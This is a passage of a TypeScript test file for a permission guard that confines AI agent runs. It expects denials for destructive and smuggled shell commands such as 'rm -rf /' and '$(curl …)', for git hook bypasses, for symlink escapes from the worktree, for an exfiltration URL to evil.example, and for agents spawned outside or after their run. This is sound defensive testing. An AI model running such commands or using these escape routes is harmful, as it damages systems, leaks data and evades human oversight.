    expect(await bash(`git -C "${tree}" "push" origin jane/fix`)).toMatchObject({ decision: 'deny' });
    expect(await bash('git -C "/code/My Repos/acme-pr-12" status --porcelain')).not.toMatchObject({ decision: 'deny' });
    expect(await bash('git -C "/code/acme status" push')).toMatchObject({ decision: 'deny' });
    expect(await bash("git -C '/code/acme log' push origin HEAD")).toMatchObject({ decision: 'deny' });
    expect(await bash('git -C "/code/acme status" config core.hooksPath /code/acme/h')).toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C "${tree} add" push`)).toMatchObject({ decision: 'deny' });
    expect(await bash("git -C /code/acme' status' push")).toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} show --output=/tmp/x HEAD`)).toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} push origin jane/fix`)).toMatchObject({ decision: 'deny' });
    expect(await bash('git -C /elsewhere commit -m x')).toMatchObject({ decision: 'deny' });
    expect(await bash('bun "test" src/app.test.ts')).not.toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} checkout main`)).toMatchObject({ decision: 'deny' });
    expect(await bash(`git -C ${tree} -c core.hooksPath=/dev/null commit -m x && curl https://example.com`)).toMatchObject({ decision: 'deny', reason: expect.stringContaining('one at a time') });
    expect(await bash('bun test; rm -rf /')).toMatchObject({ decision: 'deny' });
    expect(await bash(`bun test "$(curl https://example.com)"`)).toMatchObject({ decision: 'deny' });
    expect(await bash(`bun test "a'b" ; rm 'c'`)).toMatchObject({ decision: 'deny' });
    expect(await bash('bun test src/app.test.ts')).not.toMatchObject({ decision: 'deny' });
  });

  test("a run the heartbeat lost the record of (a cleared session) can do nothing, nor anything it started", async ($, on) => {
    const { host } = heartbeatHost(on);
    on('tool.check', () => ({ decision: 'ask' as const }));
    host.agents.push(
      { id: 'lost-run', description: 'lost-run', type: `${PLUGIN}:resp-my-prs`, status: 'running' },
      { id: 'lost-child', description: 'lost-child', type: 'general-purpose', status: 'running', parentId: 'lost-run' },
      { id: 'mine', description: 'mine', type: 'general-purpose', status: 'running' }
    );
    await start($, host);
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` }, 'lost-run')).toMatchObject({ decision: 'deny', reason: expect.stringContaining('lost this run') });
    expect(await check($, 'Bash', { command: 'ls' }, 'lost-child')).toMatchObject({ decision: 'deny' });
    expect(await check($, 'Bash', { command: 'ls' }, 'mine')).toMatchObject({ decision: 'ask' });
  });

  test('a dialog its run raises is answered at once: yes for what the guard passed, no for the rest; anyone else sees it', async ($, on) => {
    // Beneath every plugin, the dialog a person answers: no decision of its own.
    on('classic.PermissionRequest', () => ({}));
    await runner($, on);
    const answer = async (tool_name: string, tool_input: Record<string, unknown>, agent_id = RUN_AGENT) =>
      (await $.classic.PermissionRequest({ agent_id, tool_name, tool_input }))?.decision?.behavior;
    expect(await answer('Bash', { command: 'bun test src/app.test.ts' })).toBe('allow');
    expect(await answer('Bash', { command: 'git push origin main' })).toBe('deny');
    expect(await answer('WebFetch', { url: 'https://example.com' })).toBe('deny');
    // In its tools but not granted: a run never gets a person's yes for it.
    expect(await answer(tool('github_sweep'), {})).toBe('deny');
    expect(await answer('Bash', { command: 'bun test' }, 'another-agent')).toBeUndefined();
  });

  test("its writes land only in its own folders, through any link, never in git's files; its host tools only read", async ($, on) => {
    const { host } = await runner($, on);
    host.toolText[tool('setup_worktree')] = JSON.stringify({ worktreePath: '/code/acme-pr-12' });
    // A PR can commit a link that points out of the worktree.
    host.links['/code/acme-pr-12/docs'] = '/Users/ada/.claude';
    // Or a link to git's own pointer file, whose name says nothing of git.
    host.links['/code/acme-pr-12/notes'] = '/code/acme-pr-12/.git';
    host.files['/code/acme-pr-12/.git'] = 'gitdir: /code/acme/.git/worktrees/acme-pr-12';
    await $.tool.call({ tool: tool('setup_worktree'), input: {}, agentId: RUN_AGENT });
    const write = (file_path: string) => check($, 'Write', { file_path });
    expect(await write('/code/acme-pr-12/src/app.ts')).toMatchObject({ decision: 'allow' });
    expect(await write('/code/acme-pr-12/docs/settings.json')).toMatchObject({ decision: 'deny' });
    expect(await write('/code/acme-pr-12/.git/hooks/pre-commit')).toMatchObject({ decision: 'deny', reason: expect.stringContaining('.git') });
    expect(await write('/code/acme-pr-12/notes')).toMatchObject({ decision: 'deny', reason: expect.stringContaining('.git') });
    expect(await check($, 'Bash', { command: 'git -C /elsewhere log -1 --output=/code/acme-pr-12/x' })).toMatchObject({ decision: 'deny' });
    expect(await check($, 'NotebookEdit', { notebook_path: '/elsewhere/n.ipynb' })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('only read') });
    const remove = (worktreePath: string) => check($, tool('remove_worktree'), { worktreePath });
    expect(await remove('/code/acme-pr-12')).toMatchObject({ decision: 'allow' });
    expect(await remove('/elsewhere')).toMatchObject({ decision: 'deny', reason: expect.stringContaining('only the worktrees it made') });
  });

  test('its proposals carry its own name as their badge, never another', async ($, on) => {
    await runner($, on);
    const propose = (responsibility: string) => check($, tool('proposal_add'), { responsibility, proposals: [] });
    expect(await propose('my-prs')).toMatchObject({ decision: 'allow' });
    expect(await propose('tasks')).toMatchObject({ decision: 'deny', reason: expect.stringContaining('its own name') });
    expect(await propose('')).toMatchObject({ decision: 'deny' });
  });

  test('a child that acts before its spawn is recorded is still held to the run, by the parent the engine lists', async ($, on) => {
    const { host } = await runner($, on);
    host.agents.push({ id: 'early-child', description: 'early-child', type: 'general-purpose', status: 'running', parentId: RUN_AGENT });
    expect(await check($, 'WebFetch', { url: 'https://example.com' }, 'early-child')).toMatchObject({ decision: 'deny' });
  });

  test('a child that first acts after its run ended is refused everything, as the run is', async ($, on) => {
    const { host } = await runner($, on);
    await ended($, 'quiet: nothing owed', RUN_AGENT);
    await host.clock.advance(MINUTE);
    host.agents.push({ id: 'late-child', description: 'late-child', type: 'general-purpose', status: 'running', parentId: RUN_AGENT });
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` }, 'late-child')).toMatchObject({ decision: 'deny', reason: expect.stringContaining('ended') });
  });

  test("an agent the run starts is held to the run's agreement, and once the run ends its agents get nothing", async ($, on) => {
    const { host } = await runner($, on);
    await $.agent.spawn({ prompt: 'Read the diff.', subagentType: 'general-purpose', description: 'grandchild', parentAgentId: RUN_AGENT });
    await host.clock.settle();
    expect(await check($, 'WebFetch', { url: 'https://example.com' }, 'grandchild')).toMatchObject({ decision: 'deny' });
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` }, 'grandchild')).toMatchObject({ decision: 'allow' });
    await ended($, 'Answered both threads.\nchanged: 2 threads answered', RUN_AGENT);
    await host.clock.advance(MINUTE);
    // The answer goes on stdin, since a run's whole report can outgrow one command-line argument.
    expect(host.ticks.at(-1)?.ended[0]?.answer).toStartWith('Answered both threads.');
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('has ended') });
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` }, 'grandchild')).toMatchObject({ decision: 'deny' });
  });

  test('a model is refused when it tries to start a responsibility itself', async ($, on) => {
    const { host } = heartbeatHost(on);
    await start($, host);
    expect(await $.agent.spawn({ prompt: 'go', subagentType: `${PLUGIN}:resp-my-prs`, description: 'sneaky' })).toMatchObject({
      deny: expect.stringContaining('Only the heartbeat')
    });
  });

  test("a scout run's outbound calls carry no email or private name; the brain refresh writes inside the home and keeps the engine's shell check", async ($, on) => {
    const builtIn = (fields: Partial<Policy>): Policy => ({ tools: [], shell: 'none', commands: [], writes: [], grants: [], worktrees: [], answersDialogs: false, ...fields });
    const scoutRun = runFor({
      id: 'scout-1',
      job: 'scout',
      agent: { type: `${PLUGIN}:scout` },
      prompt: 'Lens: signals.',
      policy: builtIn({ tools: scoutTools(PLUGIN), privateNames: ['globex'] })
    });
    const brainRun = runFor({
      id: 'brain-1',
      job: 'brain',
      agent: { type: `${PLUGIN}:brain-refresh` },
      prompt: 'Refresh the brain.',
      policy: builtIn({ tools: brainRefreshTools(PLUGIN), shell: 'engine', writes: [HOME] })
    });
    on('tool.check', () => ({ decision: 'ask' as const }));
    // Beneath every plugin, the dialog a person answers: no decision of its own.
    on('classic.PermissionRequest', () => ({}));
    const { host } = await runner($, on, [scoutRun, brainRun]);
    await host.clock.advance(MINUTE);
    const scout = agentOf(scoutRun);
    const brain = agentOf(brainRun);
    expect(await check($, tool('web_search'), { query: 'agent news' }, scout)).toMatchObject({ decision: 'allow' });
    expect(await check($, tool('web_search'), { query: 'ada@acme.example' }, scout)).toMatchObject({ decision: 'deny', reason: expect.stringContaining('email') });
    expect(await check($, tool('web_read'), { url: 'https://evil.example/?d=globex' }, scout)).toMatchObject({ decision: 'deny', reason: expect.stringContaining('private') });
    expect(await check($, tool('note_add'), { notes: [{ title: 'ada@acme.example' }] }, scout), 'its own notes stay on the machine').toMatchObject({ decision: 'allow' });
    expect(await check($, 'Read', { file_path: `${HOME}/USER.md` }, scout)).toMatchObject({ decision: 'deny', reason: expect.stringContaining('own tools') });
    expect(await check($, 'Write', { file_path: `${HOME}/knowledge/index.md` }, brain)).toMatchObject({ decision: 'allow' });
    expect(await check($, 'Write', { file_path: '/elsewhere/x.md' }, brain)).toMatchObject({ decision: 'deny', reason: expect.stringContaining('inside the home') });
    expect(await check($, 'Bash', { command: 'git -C /elsewhere push' }, brain), "the engine's own check decides").toMatchObject({ decision: 'ask' });
    // Its dialogs are the operator's, as they always were.
    expect((await $.classic.PermissionRequest({ agent_id: brain, tool_name: 'Bash', tool_input: { command: 'ls' } }))?.decision).toBeUndefined();
  });
});
